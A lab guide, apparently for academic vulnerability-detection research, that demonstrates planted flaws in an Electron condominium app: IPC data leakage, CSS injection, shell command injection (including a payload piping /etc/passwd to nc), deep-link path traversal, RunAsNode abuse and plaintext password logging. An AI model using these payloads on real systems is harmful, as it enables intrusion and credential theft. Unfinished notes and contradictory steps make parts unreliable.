# Condominium App: Vulnerability Demonstration Guide

> **Warning:** This academic prototype intentionally contains security vulnerabilities for static-analysis and vulnerability-detection research.
>
> Run all demonstrations in a disposable virtual machine or isolated lab environment. Do not use real credentials, personal data, or production documents. Do not expose the application to untrusted networks.

## 1. Overview

The application is an Electron-based condominium management prototype with administration/resident chat, document upload and archive, drag-and-drop import, and polls.

The project contains the following vulnerability test cases:

| ID | Vulnerability | Main component |
|---|---|---|
| V1 | Remote content in a privileged window | `main.js`, `preload.js`, `renderer.js` |
| V2 | CSS content injection | `faultProcessor.js` |
| V3 | Data-to-sink / command injection | `main.js` |
| V4 | Custom-protocol / deep-link injection | `main.js` |
| V5 | Supply-chain compromise | Intentionally omitted |
| V6 | Missing Electron runtime hardening | `package.json` |
| V7 | Local state access (unprotected local data) | TODO PLS COMPLETE |

## 2. V1: Remote Content in a Privileged Window

### Objective

Demonstrate that a remote webpage opened through the application's link-preview functionality may inherit the application's privileged preload script.

The relevant components are `chat:openLinkPreview` in `main.js`, the link-preview functionality in `renderer.js`, and the generic `invoke()` method exposed by `preload.js`.

The security concern is that remote content may obtain access to IPC functionality through `window.condoAPI`.

### Step 1: Check the test webpage

Check the file named `v1-test.html`:

**Important:** The `poll:create` arguments are illustrative. Check the actual IPC handler in `main.js` and adapt the object to its expected argument format.

### Step 2: Start a local HTTP server

Open a terminal in the directory containing `v1-test.html`:

```bash
python3 -m http.server 8000 --bind 127.0.0.1
```

The webpage should be available at:

```text
http://127.0.0.1:8000/v1-test.html
```

Open a second terminal and run:
``` bash
nc -lvnp 9000
```

### Step 3: Open the application

1. Start the application using `npm start`.
2. Log in using one of the demonstration profiles.
3. **Log in as the administrator account** (`admin` / `Admin-demo-2026!`), not
   as `resident`. `poll:create` is the only unauthenticated-origin IPC channel
   left reachable from a remote frame (see note below), and it still checks
   `session.role === 'administrator'`. Since `session` is a single
   process-wide variable, logging in as admin in the main window is enough —
   the remote preview window inherits that global role check.
4. Send the URL below in a chat message:

```text
http://127.0.0.1:8000/v1-test.html
```

5. Use the application's **Open in app** button.
5. The webpage should open in a separate Electron window.

### Step 4: Test IPC access

1. Click **Test IPC access**.
2. Observe the output.
3. Check whether the request reaches the `poll:create` IPC handler.
4. Check whether the operation is accepted or rejected.


### V1-B (variant): unauthenticated data exfiltration

`chat:history` and `docs:list` require no role at all (not even
`administrator`), only that *some* user is logged in and the chat already has
messages. This is a weaker but login-independent way to demonstrate V1 —
useful if you want a variant that does not depend on which demo account is
signed in:

```html
<script>
async function leak() {
  const history = await window.condoAPI.invoke("chat:history");
  const docs = await window.condoAPI.invoke("docs:list");
  document.getElementById("result").textContent =
    JSON.stringify({ history, docs }, null, 2);
}
</script>
```

Call `leak()` the same way as `testIPC()` in Step 4. A non-empty result shows
that remote content can silently read private chat history and the document
archive without any privilege check, regardless of which account is logged in.

## 3. V2: CSS Content Injection

### Objective

Demonstrate the sanitization-order problem in `sanitizeStyleValue()` inside `faultProcessor.js`.

The filter removes `url()` and `attr()` before stripping CSS comments. As a result, a CSS function name split by a comment may be reassembled after the initial filtering step.

THIS TEST DOES NOT WORK NEEDS FIX!!!!

### Test payload

```css
background-image: u/**/rl(http://127.0.0.1:8000/v2-test);
```

The important part is:

```css
u/**/rl(...)
```

### Step 1: Start a local HTTP server

Use the following command in a test directory:

```bash
python3 -m http.server 8000
```

This provides a local endpoint for observing requests.

### Step 2: Submit the CSS payload

Use the application's functionality that processes Markdown-like content through `faultProcessor.js`.

Submit the following style value:

```html
<span style="background-image:url(http://127.0.0.1:8000/v2-test)">V2 CSS injection test</span>
```

If the application only accepts CSS through a Markdown or HTML input, place the value in the corresponding supported input field.

### Step 3: Inspect the result

Check the HTML produced by `faultProcessor.js`, whether the CSS comment was removed, whether the resulting CSS contains a reconstructed `url(...)` function, and whether the browser attempts to request `/v2-test`.

### Expected result

If the sanitization-order issue is present, the comment may be removed after the function-filtering stage, leaving a reconstructed CSS function.

The local HTTP server may show a request for `/v2-test`.

## 4. V3: Data-to-Sink Injection

### Objective

Demonstrate two separate data-to-sink paths in `main.js`:

1. `chat:previewAttachment`: an attachment reference is interpolated into a shell command.
2. `docs:open`: a document path is passed to `execFile()`.

These paths must be tested separately.

### V3-A: Attachment reference injection

#### Test payload

this vulnerability is on the archive search !!!!

```text
"; gnome-calculator; echo "
```

This is a shell-syntax test marker. Its effect depends on the exact command construction and quoting used by `chat:previewAttachment`.

**Important fix:** the reference must *start with the name of a document that
actually exists* (e.g. `test.txt`, which ships in `data/documents/`), because
`scanForAttachmentPreview()` in `renderer.js` only attaches the "View
Preview" button when `ref.startsWith(filename)` for a real file. A bare
`test"; ...` payload (without `.txt`) never matches any filename, so the
preview button never renders and the exploit cannot be triggered through the
chat UI. `test.txt"; ...` matches `test.txt` and renders the button.

Deliver it as an actual chat message so the attack chain matches the Data
adversary scenario (content injection -> UI match -> command injection):

THIS ONE IS CORRECT AND IT IS ON THE CHAT SIMILAR TO V2

```html
<span data-ref="test.txt&quot;; echo V3_TEST_MARKER; echo &quot;">test.txt</span>
```

Type this literally into the chat input. `toSafeChatHtml()` allows `span` with
`data-ref`, and the `&quot;` entities decode to literal `"` characters once
parsed, breaking out of the handler's `"${DOCUMENTS_DIR}/${ref}"` quoting.

#### Optional stronger variant: real exfiltration

To go beyond a marker and actually exfiltrate data, use a document that
exists and is more sensitive, and a **raw TCP listener** (not an HTTP
server, since the payload pipes to `nc`, not an HTTP client):

```text
nc -lvnp 8000
```

```html
<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 8000 #">internal_regulations.txt</span>
```

`internal_regulations.txt` is the real filename (single underscore) seeded by
`prepareData()`; double-check it matches exactly or the UI match fails the
same way as above.

#### Step 1: Inspect the handler

Open `src/main/main.js` and find:

```javascript
chat:previewAttachment
```

Check how the `data-ref` value is received, how the reference is validated, how the command is constructed, and whether the command is passed to `exec`, `execFile`, or another process API.

#### Step 2: Prepare a test attachment

1. Start the application.
2. Upload or create a harmless test attachment.
3. Send a chat message containing a reference to that attachment.
4. Use the application's attachment-preview functionality.

#### Step 3: Test the reference validation

Use the test payload as the reference value only in the isolated test instance:

```text
test"; echo V3_TEST_MARKER; echo "
```

The actual field or HTML attribute must be identified from the renderer code.

#### Step 4: Observe the result

Inspect the command constructed by the handler, the process output, and the application logs.

#### Expected result

If the value is interpolated into a shell command without safe argument handling, the shell may interpret the injected syntax separately from the intended filename.

The appearance of `V3_TEST_MARKER` in the process output is evidence that the value was interpreted as shell syntax rather than as a literal attachment reference.

**Note:** This payload depends on the exact command string. If the handler uses different quoting or a different shell, the syntax may need to be adapted.

### V3-B: Document opening

#### Objective

Check whether the document-opening functionality passes uploaded document paths to an external process without sufficiently restricting what can be opened.

#### Step 1: Create a harmless test document

Create a text file named `v3-test.txt` with the following content:

```text
V3 DOCUMENT OPEN TEST
This is a harmless document used to test the document-opening functionality.
```

#### Step 2: Upload the document

1. Start the application.
2. Upload `v3-test.txt` using the document upload functionality.
3. Confirm that it appears in the document archive.

#### Step 3: Open the document

Use the application's normal document-opening functionality.

#### Step 4: Inspect the handler

Find:

```javascript
docs:open
```

Check how the supplied document path is validated and passed to `execFile()`.

#### Expected result

The document should open using the application's configured external-opening mechanism.

The security assessment should establish whether the handler restricts paths to the intended documents directory and safely handles uploaded content.

Use only harmless text files for this demonstration. Do not execute uploaded scripts or binaries.

## 5. V4: Custom Protocol / Deep-Link Injection

### Objective

Demonstrate the security risks in the custom `condo://` protocol handlers.

The relevant functions are `handleDeepLink()` and `registerProtocolHandler()`.

The prototype contains two paths: `condo://open-doc/...` and `condo://search?q=...`.

### V4-A: Document path handling

#### Test URL

```text
condo://open-doc/construction-work.sh
```

This checks the normal document-opening path.

To test path confinement without accessing real system files, create a harmless canary file in the project root.

#### Step 1: Create a canary file

`DOCUMENTS_DIR` is `data/documents/`, one level below the project root, so a
single `../` only reaches `data/`, not the project root. Create
`v4-canary.txt` **inside `data/`** (i.e. `data/v4-canary.txt`, one level above
`data/documents/`), not in the project root:

```text
V4 PATH CONFINEMENT TEST
This file is outside the documents directory and contains no sensitive information.
```

#### Step 2: Trigger the normal deep link

Run:

```text
condo://open-doc/construction-work.sh
```
npx electron . "condo://open-doc/construction-work.sh"
```

Observe whether the application handles the request.

#### Step 3: Test path confinement

In the isolated lab, use a traversal path targeting only the harmless canary file:

```text
condo://open-doc/%2E%2E%2Fv4-canary.txt
```

The encoded path represents:

```text
../v4-canary.txt
```

(`path.join(DOCUMENTS_DIR, '../v4-canary.txt')` resolves to `data/v4-canary.txt`
— confirmed against the actual handler code. To instead reach the project
root, use a double traversal: `condo://open-doc/%2E%2E%2F%2E%2E%2Fv4-canary.txt`,
which decodes to `../../v4-canary.txt`, and place the canary file at the
project root as originally described.)

#### Step 4: Observe the result

Check whether the application rejects the path, resolves it within the documents directory, or opens the canary file outside the documents directory.

#### Expected result

If the handler joins the decoded path to the documents directory without applying the safe-path validation used elsewhere, the canary file may be opened despite being outside the intended directory.

This demonstrates a path-confinement failure.

### V4-B: Search parameter handling

#### Objective

Check whether the `q` parameter is interpolated into a shell command.

#### Step 1: Inspect the handler

Find the `condo://search` handling code in `main.js`.

Check how the query parameter is decoded, how the search command is constructed, whether the command uses a shell, and whether the query is passed as a separate argument or interpolated into a command string.

#### Step 2: Prepare a harmless test URL

The following URL contains a shell-syntax marker:

```text
condo://search?q=test%3B%20echo%20V4_TEST_MARKER
```
npx electron . "condo://search?q=test%3B%20echo%20V4_TEST_MARKER"
```
Decoded query:

```text
test; echo V4_TEST_MARKER
```

#### Step 3: Trigger the URL

Use the operating system's protocol handling to open the URL while the application is running.

For example, on Linux:

```bash
xdg-open 'condo://search?q=test%3B%20echo%20V4_TEST_MARKER'
```

Protocol registration must already be configured. Behaviour can differ between a development run and a packaged build.

#### Step 4: Observe the result

Inspect the application's logs and the process output.

#### Expected result

If the query is interpolated into a shell command without safe argument handling, the shell may interpret the injected syntax.

The appearance of `V4_TEST_MARKER` in the relevant process output is evidence of command interpretation.

**Important:** This test depends on the actual command construction. If the handler does not use a shell, or quotes the query safely, this payload should not execute.

## 6. V6: Missing Electron Runtime Hardening

### Objective

Assess whether the packaged Electron application has the expected runtime protections.

This vulnerability is not demonstrated through a user-input payload. It must be assessed against an actual packaged build.

### Step 1: Inspect package.json

Open `package.json` and find the `build` section.

Check whether Electron Fuses are configured.

The relevant protections include `RunAsNode` and `EnableNodeCliInspectArguments`.

Also check whether the packaged application has an archive-integrity verification mechanism configured.

### Step 2: Search the project configuration

On Linux:

```bash
grep -RniE "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity" package.json .
```

On Windows PowerShell:

```powershell
Get-ChildItem -Recurse -File |
    Select-String -Pattern "electronFuses|runAsNode|enableNodeCliInspectArguments|integrity"
```

Review the results rather than treating the absence of one configuration keyword as conclusive proof.

### Step 3: Create a packaged build

Run:

```bash
npm run package
```

The configured output depends on the operating system and the `electron-builder` targets.

### Step 4: Assess the packaged application

`npm run package` produces `dist/linux-unpacked/` (the unpacked app, fastest
to inspect) and `dist/CondoApp-0.1.0.AppImage` (the distributable). Use
`dist/linux-unpacked/` directly — no need to extract the AppImage unless you
specifically want to test the distributable artifact.

#### Step 4.1: Find the executable

```bash
ls dist/linux-unpacked/
```

electron-builder names the executable after `build.productName`
(`CondoApp` in `package.json`), so look for `dist/linux-unpacked/condominium-app`
or `dist/linux-unpacked/CondoApp` — the exact casing depends on the
electron-builder version; `ls` will show you which one exists.

#### Step 4.2: Read the Fuses with the official tool

Electron Fuses are bits burned into the Electron binary at package time; you
read them with the `@electron/fuses` CLI (no need to add it as a project
dependency, `npx` fetches it on demand):

```bash
npx @electron/fuses read --app dist/linux-unpacked/condominium-app
```

This prints every fuse and its state (`Enabled`/`Disabled`), including
`RunAsNode` and `EnableNodeCliInspectArguments`. Because `package.json` has no
`build.electronFuses` key at all, expect both to still be at Electron's
built-in default (enabled), which is the vulnerability: a hardened package
should explicitly disable both.

#### Step 4.3: Prove `RunAsNode` is actually exploitable

If the reader shows `RunAsNode: Enabled`, demonstrate the impact directly —
this turns the packaged app into an arbitrary Node.js interpreter, a full
Local-adversary code-execution primitive that bypasses the application
entirely:

```bash
ELECTRON_RUN_AS_NODE=1 dist/linux-unpacked/condominium-app -e "console.log(require('os').userInfo())"
```

If this prints the OS user info instead of launching the GUI, the fuse is
live and exploitable.

#### Step 4.4: Prove `EnableNodeCliInspectArguments` is actually exploitable

```bash
dist/linux-unpacked/condominium-app --inspect=9229 &
sleep 2
curl -s http://127.0.0.1:9229/json/version
kill %1
```

A JSON response (rather than a connection error) means the flag was honored
and a debugger can attach to the running app's Node context — including the
main process, i.e. full Node.js access.

#### Step 4.5: Check archive-integrity enforcement

Electron's embedded ASAR-integrity check requires two fuses together
(`OnlyLoadAppFromAsar` and `EnableEmbeddedAsarIntegrityValidation`) *and*
electron-builder computing and embedding the header hash at build time.
Without `electronFuses` configured, neither is set, so you can tamper with
the packaged code and it will still run unmodified:

```bash
npx asar extract dist/linux-unpacked/resources/app.asar /tmp/extracted
echo "console.log('TAMPERED BUILD RAN');" >> /tmp/extracted/src/main/main.js
npx asar pack /tmp/extracted dist/linux-unpacked/resources/app.asar
dist/linux-unpacked/condominium-app
```

If the app starts normally and you see `TAMPERED BUILD RAN` in the terminal,
there is no integrity verification: an attacker with local write access to
the installed app (V6/local adversary) can modify it silently.

### Expected result

If the packaged application leaves these protections enabled or does not apply the expected integrity protections, document the missing hardening.

**Important:** `npm start` is not sufficient evidence for this vulnerability. The assessment must use the packaged application.

## 6b. V7: Local State Access (Unprotected Local Data)

### Objective

Demonstrate that the application protects one piece of local state correctly
(the remembered session, via `safeStorage` + `chmod 0600`) but leaves other
locally persisted data completely unprotected — plain text, default file
permissions, in the same `userData` directory. A Local adversary (unprivileged
code or another OS account able to read the current user's files, which on a
typical single-user desktop is just "any other process running as that
user") does not need to touch the app's UI or IPC surface at all; reading the
files is enough.

Two independent instances are seeded in `main.js`:

### V7-A: Plaintext credential log

`auth:login` writes every login attempt — username, **password**, and
success/failure — to `auth-debug.log`, framed in the code comments as
leftover "support" diagnostic logging. Unlike `SESSION_FILE`, this file is
never `chmod`'d.

#### Step 1: Find `userData`

Electron's `userData` path depends on the OS and `appId`/`productName`; for a
dev run (`npm start`) it is typically:

- Linux: `~/.config/condominium-app/`
- macOS: `~/Library/Application Support/condominium-app/`
- Windows: `%APPDATA%\condominium-app\`

#### Step 2: Trigger some login attempts

1. `npm start`
2. Try logging in with a deliberately wrong password once.
3. Log in successfully as `resident`.

#### Step 3: Read the log as the Local adversary would

```bash
cat ~/.config/condominium-app/auth-debug.log
```

#### Expected result

The file contains both attempts in plain text, including the literal
password typed into the form, e.g.:

```text
2026-...Z user="resident" password="wrong-one" success=false
2026-...Z user="resident" password="Resident-demo-2026!" success=true
```

No decryption, no privilege escalation, and no interaction with the running
app is needed to read this — any local process with normal filesystem access
to the user's profile can recover every credential ever typed.

### V7-B: Vote-anonymity break via plaintext poll persistence

Casting a vote implies an expectation of secrecy, but `poll:cast-vote` keeps
`poll.votes[name] = option` and now persists that exact mapping to
`polls.json`, in plain text, with default permissions.

#### Step 1: Create a poll and vote

1. Log in as `admin`, create a poll (e.g. "Approve the new elevator?").
2. Log out, log in as `resident`, cast a vote.

#### Step 2: Read the file as the Local adversary

```bash
cat ~/.config/condominium-app/polls.json
```

#### Expected result

```json
[
  {
    "id": 1,
    "title": "Approve the new elevator?",
    "options": ["Yes", "No"],
    "votes": { "João Pereira (Unit 3B)": "Yes" }
  }
]
```

The resident's real name is mapped directly to their vote. As you noted,
this is not a privilege-escalation bug — no authorization was bypassed and
no new capability was gained — but it is squarely a V7 instance: confidential
local state (here, something the application's own domain model implies
should be anonymous) is stored without any protection, and a Local adversary
recovers it without ever going through the app.

## 8. V5: Intentionally Out of Scope

V5 is intentionally omitted.

A convincing supply-chain compromise would require a compromised dependency or a deliberately malicious package lifecycle script. That is outside the intended scope of this prototype.

No malicious dependency or lifecycle script should be introduced for this demonstration.

## 9. Evidence Collection

For each vulnerability, collect evidence that demonstrates the relevant behaviour.

| Vulnerability | Suggested evidence |
|---|---|
| V1 | Screenshot of remote page and IPC test result |
| V2 | Submitted CSS value, sanitized output, and local HTTP request |
| V3-A | Attachment reference, handler code, and process output |
| V3-B | Uploaded harmless document and document-opening result |
| V4-A | Deep-link URL and canary-file opening result |
| V4-B | Search URL and process output |
| V6 | `package.json`, packaging output, and packaged-runtime assessment |
| V7-A | `auth-debug.log` contents showing a plaintext password |
| V7-B | `polls.json` contents showing a name-to-vote mapping |

## Scope and safety

These vulnerabilities are intentional test cases, not recommended
implementation patterns. Run the application only in a disposable virtual
machine or another isolated test environment. Do not use real personal data,
credentials, or documents.
